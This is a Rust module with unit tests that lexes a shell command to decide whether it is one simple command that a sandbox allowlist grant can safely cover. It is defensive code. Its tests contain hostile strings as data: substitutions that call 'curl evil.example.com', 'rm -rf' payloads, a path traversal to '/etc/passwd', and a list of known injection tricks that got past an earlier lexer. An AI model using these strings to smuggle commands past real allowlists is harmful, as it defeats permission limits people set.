//! Reading a shell command the way a shell would, to answer one question:
//! is this ONE simple command, or can it start something else?
//!
//! A grant (a `sandbox.shell_whitelist` entry or a `shell:` allow pattern) is
//! written as text and matched against text, but the shell runs what the text
//! MEANS. `flutter test *` matches `flutter test $(curl evil)` as text, and the
//! shell then runs `curl evil`. So a grant covers a command only when the
//! command is one simple command: no second command can start inside it.
//!
//! The command is lexed, quote by quote, not scanned for a list of characters:
//! the same `$(` is live in the open and inside double quotes, and inert inside
//! single quotes or after a backslash. A command that does not lex (an open
//! quote, an open substitution) is not simple, so it is not covered.
//!
//! Not simple (each starts or can start another command):
//! - an unquoted `|`, `||`, `&&`, `;`, `&`, a newline or carriage return,
//!   a `(` or `)` (subshell, `<(..)`, `>(..)`);
//! - command substitution, `$(..)` or backticks, in the open or in double quotes;
//! - a leading variable assignment (`FOO=1 cmd`), which changes what runs;
//! - a backslash before a newline;
//! - a comment (its quotes do not count to the shell);
//! - any `$` form but `$name`, `${name}` and the special parameters: `$'..'`,
//!   `$[..]` and `${name...}` operators can run commands.
//!
//! - an unquoted `{` other than the empty pair `{}`: bash brace expansion can
//!   build a backtick out of `{Z..a}`.
//!
//! The lexer accepts what it understands and refuses the rest.
//!
//! Redirections: a grant does NOT cover writing or reading a file with `>`,
//! `>>`, `&>`, `<` or a here-document. Only `N>&M` / `>&-` (file descriptor
//! duplication) and a redirect to `/dev/null` are part of a simple command, so
//! `cmd 2>&1` and `cmd 2>/dev/null` keep their grant.

/// What lexing one command found.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Analysis {
    /// True when the command is one simple command (see the module docs).
    pub simple: bool,
    /// The text of every command or backtick substitution, nested ones
    /// included, in the order they open. Used so a deny rule still sees a
    /// command that runs inside a substitution.
    pub nested: Vec<String>,
    depth: usize,
}

/// True when `cmd` is one simple command that no grant text can be stretched
/// over. Empty text is not a command.
pub fn is_simple_command(cmd: &str) -> bool {
    analyze(cmd).simple
}

/// The commands that run inside `$(..)` and backticks in `cmd`, at any depth.
pub fn nested_commands(cmd: &str) -> Vec<String> {
    analyze(cmd).nested
}

/// Lex `cmd`. Never fails: whatever does not lex makes it not simple.
pub fn analyze(cmd: &str) -> Analysis {
    analyze_at(cmd, 0)
}

/// Substitutions nested deeper than this are not read: the command is already
/// not simple, and reading on would recurse without bound.
const MAX_DEPTH: usize = 8;

/// The characters a shell trims around a command. Not `str::trim`: to `sh` a
/// no-break space or a form feed is part of a file name.
pub const BLANKS: [char; 3] = [' ', '\t', '\n'];

fn analyze_at(cmd: &str, depth: usize) -> Analysis {
    // Trailing newlines start nothing. A `\r` is an ordinary byte to the
    // shell (`>&1\r` names a file), so it stays and is refused.
    let cmd = cmd.trim_end_matches(BLANKS);
    let mut out = Analysis {
        simple: !cmd.trim_matches(BLANKS).is_empty(),
        nested: Vec::new(),
        depth,
    };
    // The shell joins a line ending in a backslash before it reads it, so the
    // joined text is what names the nested commands; the command is not simple.
    if cmd.contains("\\\n") {
        out.simple = false;
    }
    let chars: Vec<char> = cmd.replace("\\\n", "").chars().collect();
    lex(&chars, &mut out);
    out
}

#[derive(Clone, Copy, PartialEq, Eq)]
enum Quote {
    None,
    Single,
    Double,
}

fn lex(chars: &[char], out: &mut Analysis) {
    let mut quote = Quote::None;
    let mut i = 0usize;
    let mut at_word_start = true;
    let mut first_word = true;
    let mut first_word_text = String::new();
    while i < chars.len() {
        let c = chars[i];
        match quote {
            Quote::Single => {
                if c == '\'' {
                    quote = Quote::None;
                }
                i += 1;
            }
            Quote::Double => match c {
                '"' => {
                    quote = Quote::None;
                    i += 1;
                }
                '\\' => i += 2,
                '$' => {
                    i = dollar(chars, i, true, out);
                }
                '`' => {
                    i = backtick(chars, i + 1, out);
                }
                _ => i += 1,
            },
            Quote::None => {
                let was_word_start = at_word_start;
                at_word_start = false;
                match c {
                    '\'' => {
                        quote = Quote::Single;
                        i += 1;
                        if first_word {
                            first_word_text.push('x');
                        }
                    }
                    '"' => {
                        quote = Quote::Double;
                        i += 1;
                        if first_word {
                            first_word_text.push('x');
                        }
                    }
                    '\\' => {
                        if matches!(chars.get(i + 1), Some('\n') | Some('\r') | None) {
                            out.simple = false;
                        }
                        i += 2;
                        if first_word {
                            first_word_text.push('x');
                        }
                    }
                    '\n' | '\r' | '|' | ';' | '(' | ')' => {
                        out.simple = false;
                        i += 1;
                    }
                    '`' => {
                        out.simple = false;
                        i = backtick(chars, i + 1, out);
                    }
                    '$' => {
                        let next = dollar(chars, i, false, out);
                        if first_word {
                            first_word_text.push('x');
                        }
                        i = next;
                    }
                    '&' => {
                        // `>&` is file descriptor duplication, handled with the
                        // `>` before it. Any other `&` is background or `&&`
                        // or `&>`.
                        out.simple = false;
                        i += 1;
                    }
                    '<' => {
                        out.simple = false;
                        i += 1;
                    }
                    '{' if chars.get(i + 1) == Some(&'}') => {
                        if first_word {
                            first_word_text.push_str("{}");
                        }
                        i += 2;
                    }
                    '{' => {
                        out.simple = false;
                        i += 1;
                    }
                    '>' => {
                        // `2>&1 FOO=1 cmd`: the descriptor is not a word.
                        if first_word_text.chars().all(|c| c.is_ascii_digit()) {
                            first_word_text.clear();
                        }
                        i = redirect_out(chars, i, out);
                    }
                    ' ' | '\t' => {
                        if first_word && !first_word_text.is_empty() {
                            first_word = false;
                            if is_assignment(&first_word_text) {
                                out.simple = false;
                            }
                        }
                        at_word_start = true;
                        i += 1;
                    }
                    '#' if was_word_start => {
                        out.simple = false;
                        while i < chars.len() && chars[i] != '\n' {
                            i += 1;
                        }
                    }
                    _ => {
                        if first_word {
                            first_word_text.push(c);
                        }
                        i += 1;
                    }
                }
            }
        }
    }
    if quote != Quote::None {
        out.simple = false;
    }
    if first_word && is_assignment(&first_word_text) {
        out.simple = false;
    }
}

/// `FOO=1`, `FOO+=1`, `_x=`: a word that sets a variable. Quoted characters
/// were recorded as `x`, so `"FOO=1"` (a plain word) is not an assignment only
/// when its name part is quoted.
fn is_assignment(word: &str) -> bool {
    let Some(eq) = word.find('=') else {
        return false;
    };
    let name = word[..eq].strip_suffix('+').unwrap_or(&word[..eq]);
    let name = name.split('[').next().unwrap_or(name);
    let mut it = name.chars();
    match it.next() {
        Some(c) if c.is_ascii_alphabetic() || c == '_' => {}
        _ => return false,
    }
    it.all(|c| c.is_ascii_alphanumeric() || c == '_')
}

/// A `>` in the open. `i` is its index. Returns the index to continue from.
/// Marks the command not simple unless this is fd duplication or `/dev/null`.
fn redirect_out(chars: &[char], i: usize, out: &mut Analysis) -> usize {
    let mut j = i + 1;
    if chars.get(j) == Some(&'>') {
        j += 1; // `>>`
    }
    if chars.get(j) == Some(&'&') {
        // `>&1`, `>&2`, `>&-`: duplicate or close a descriptor.
        let mut end = j + 1;
        if chars.get(end) == Some(&'-') {
            end += 1;
        } else {
            while matches!(chars.get(end), Some(c) if c.is_ascii_digit()) {
                end += 1;
            }
        }
        let ends_word = matches!(
            chars.get(end),
            None | Some(' ' | '\t' | '\n' | ';' | '|' | '&' | '<' | '>' | ')')
        );
        if end > j + 1 && ends_word {
            return end;
        }
        out.simple = false; // `>&file`
        return j + 1;
    }
    while matches!(chars.get(j), Some(' ') | Some('\t')) {
        j += 1;
    }
    let rest: String = chars[j..].iter().collect();
    let word = rest.split([' ', '\t', '\n']).next().unwrap_or_default();
    if word == "/dev/null" {
        return j + word.chars().count();
    }
    out.simple = false;
    j
}

/// A `$` at `i`, outside single quotes. Only plain parameter reads are part of
/// a simple command. Returns the index to continue from.
fn dollar(chars: &[char], i: usize, in_double: bool, out: &mut Analysis) -> usize {
    let name_char = |c: char| c.is_ascii_alphanumeric() || c == '_';
    match chars.get(i + 1) {
        Some('(') => substitution(chars, i + 2, out),
        Some('{') => {
            let mut j = i + 2;
            while matches!(chars.get(j), Some(c) if name_char(*c)) {
                j += 1;
            }
            if j > i + 2 && chars.get(j) == Some(&'}') {
                return j + 1;
            }
            // Any other `${..}` form. Lex what follows as usual so a
            // substitution inside it is still recorded.
            out.simple = false;
            i + 2
        }
        Some(&c) if name_char(c) || "?#$!@*-".contains(c) => i + 2,
        None | Some(' ' | '\t') => i + 1,
        Some('"') if in_double => i + 1,
        _ => {
            out.simple = false;
            i + 1
        }
    }
}

/// `i` is the index just after `$(`. Records the inner command and returns the
/// index just after the closing `)`. An open substitution is not simple.
fn substitution(chars: &[char], i: usize, out: &mut Analysis) -> usize {
    out.simple = false;
    let mut depth = 1usize;
    let mut quote = Quote::None;
    let mut j = i;
    while j < chars.len() {
        let c = chars[j];
        match quote {
            Quote::Single => {
                if c == '\'' {
                    quote = Quote::None;
                }
            }
            Quote::Double => match c {
                '"' => quote = Quote::None,
                '\\' => j += 1,
                _ => {}
            },
            Quote::None => match c {
                '\'' => quote = Quote::Single,
                '"' => quote = Quote::Double,
                '\\' => j += 1,
                '(' => depth += 1,
                ')' => {
                    depth -= 1;
                    if depth == 0 {
                        let inner: String = chars[i..j].iter().collect();
                        record_inner(&inner, out);
                        return j + 1;
                    }
                }
                _ => {}
            },
        }
        j += 1;
    }
    chars.len()
}

/// `i` is the index just after the opening backtick.
fn backtick(chars: &[char], i: usize, out: &mut Analysis) -> usize {
    out.simple = false;
    let mut j = i;
    while j < chars.len() {
        match chars[j] {
            '\\' => j += 1,
            '`' => {
                let inner: String = chars[i..j].iter().collect();
                record_inner(&inner, out);
                return j + 1;
            }
            _ => {}
        }
        j += 1;
    }
    chars.len()
}

fn record_inner(inner: &str, out: &mut Analysis) {
    // `$((1+2))` is arithmetic, not a command.
    if inner.starts_with('(') {
        return;
    }
    if out.depth >= MAX_DEPTH {
        return;
    }
    let text = inner.trim_matches(BLANKS);
    if !text.is_empty() {
        out.nested.push(text.to_string());
    }
    let nested = analyze_at(inner, out.depth + 1);
    out.nested.extend(nested.nested);
}

#[cfg(test)]
mod tests {
    use super::*;

    fn simple(cmd: &str) -> bool {
        is_simple_command(cmd)
    }

    #[test]
    fn plain_commands_and_arguments_are_simple() {
        assert!(simple("flutter test"));
        assert!(simple("flutter test --coverage test/a_test.dart"));
        assert!(simple("cargo test -p gait-state -- --nocapture"));
        assert!(simple("  ls -la  "));
        assert!(simple("echo ${HOME} and $HOME"));
    }

    #[test]
    fn empty_text_is_not_a_command() {
        assert!(!simple(""));
        assert!(!simple("   "));
    }

    #[test]
    fn substitution_in_the_open_or_in_double_quotes_is_not_simple() {
        assert!(!simple("flutter test $(curl evil.example.com)"));
        assert!(!simple("flutter test `curl evil.example.com`"));
        assert!(!simple("flutter test \"$(curl evil.example.com)\""));
        assert!(!simple("flutter test \"`curl evil.example.com`\""));
        assert!(!simple("flutter test <(curl evil.example.com)"));
        assert!(!simple("flutter test >(curl evil.example.com)"));
        assert!(!simple("flutter test ${x:-$(curl evil.example.com)}"));
    }

    #[test]
    fn quoted_or_escaped_text_that_only_looks_like_a_substitution_is_simple() {
        assert!(simple("echo '$(x)'"));
        assert!(simple("echo '`x`'"));
        assert!(simple("echo \\$HOME"));
        assert!(simple("echo \\$\\(x\\)"));
        assert!(simple("echo '; rm -rf /'"));
        assert!(simple("grep \"a;b\" file"));
        assert!(simple("grep 'a|b' file"));
        assert!(simple("echo \"a && b\""));
        assert!(simple("echo \"line one\nline two\""));
        assert!(simple("git commit -m 'fix (parser) & tests'"));
    }

    #[test]
    fn anything_that_starts_a_second_command_is_not_simple() {
        assert!(!simple("a; b"));
        assert!(!simple("a;"));
        assert!(!simple("a && b"));
        assert!(!simple("a || b"));
        assert!(!simple("a | b"));
        assert!(!simple("a 2>&1 | tail -60"));
        assert!(!simple("a &"));
        assert!(!simple("a\nb"));
        assert!(!simple("a\r\nb"));
        assert!(!simple("a\\\nb"));
        assert!(!simple("(a)"));
        assert!(!simple("a (b)"));
        assert!(!simple("echo $((1+2))"));
    }

    #[test]
    fn a_leading_variable_assignment_is_not_simple() {
        assert!(!simple("FOO=1 flutter test"));
        assert!(!simple("PATH=/tmp flutter test"));
        assert!(!simple("X+=1 cmd"));
        assert!(!simple("FOO=1"));
        assert!(simple("flutter test FOO=1"));
        assert!(simple("git log --format=%H"));
    }

    #[test]
    fn what_does_not_lex_is_not_simple() {
        assert!(!simple("echo 'open"));
        assert!(!simple("echo \"open"));
        assert!(!simple("echo $(open"));
        assert!(!simple("echo `open"));
        assert!(!simple("echo trailing\\"));
    }

    #[test]
    fn redirection_to_a_file_is_not_covered_but_fd_dup_and_dev_null_are() {
        assert!(!simple("flutter test > out.txt"));
        assert!(!simple("flutter test >out.txt"));
        assert!(!simple("flutter test >> out.txt"));
        assert!(!simple("flutter test 2> err.txt"));
        assert!(!simple("flutter test &> all.txt"));
        assert!(!simple("flutter test >&out.txt"));
        assert!(!simple("flutter test < in.txt"));
        assert!(!simple("cat <<EOF"));
        assert!(simple("flutter test 2>&1"));
        assert!(simple("flutter test >&2"));
        assert!(simple("flutter test 2>&-"));
        assert!(simple("flutter test > /dev/null"));
        assert!(simple("flutter test 2>/dev/null"));
        assert!(simple("flutter test >/dev/null 2>&1"));
        assert!(!simple("flutter test >/dev/nullx"));
        assert!(!simple("flutter test > /dev/null/../../etc/passwd"));
    }

    #[test]
    fn nested_commands_are_found_at_every_depth() {
        assert_eq!(nested_commands("echo $(rm -rf x)"), vec!["rm -rf x"]);
        assert_eq!(nested_commands("echo `rm -rf x`"), vec!["rm -rf x"]);
        assert_eq!(
            nested_commands("echo \"$(rm -rf x)\" $(ls $(cat y))"),
            vec!["rm -rf x", "ls $(cat y)", "cat y"]
        );
        assert!(nested_commands("echo '$(rm -rf x)'").is_empty());
        assert!(nested_commands("echo $((1+2))").is_empty());
        assert!(nested_commands("plain command").is_empty());
    }

    /// Each of these ran a second command in a real shell while an earlier
    /// version of this lexer called them simple.
    #[test]
    fn known_shell_tricks_are_not_simple() {
        for cmd in [
            "t #'\ncurl evil #'",
            "t #\"\ncurl evil #\"",
            "t \"$\\\n(curl evil)\"",
            "t $'\\''; curl evil #'",
            "t \"${a:-\"'\"}\"; curl evil #'",
            "t ${x:='a[$(curl evil)]'} ${PWD:x}",
            "t $['a[$(curl evil)]']",
            "t >&1abc",
            "t >&2/../x",
            "t >&-name",
            "a[0]=1 t",
            "2>&1 FOO=1 t",
            "t {Z..a}#'\necho INJECTED >&2\n`'",
            "t {a,b}",
            "t >&1\r",
            "\u{a0}FOO=1 t\n\r",
        ] {
            assert!(!simple(cmd), "{cmd:?}");
        }
        assert_eq!(nested_commands("t \"$\\\n(curl evil)\""), vec!["curl evil"]);
    }

    #[test]
    fn plain_parameters_and_trailing_newlines_stay_simple() {
        assert!(simple("t $1 $? $@ ${A_b} \"$HOME/x\" cost$ \"a$\""));
        assert!(simple("t a\n"));
        assert!(simple("t a#b"));
        assert!(simple("find . -name x -exec cat {} +"));
        assert!(simple("t '{a,b}' \"{c}\""));
    }

    #[test]
    fn deep_nesting_is_bounded() {
        let cmd = format!("{}x{}", "$(".repeat(20_000), ")".repeat(20_000));
        assert!(!simple(&cmd));
        assert!(nested_commands(&cmd).len() <= 8);
    }
}
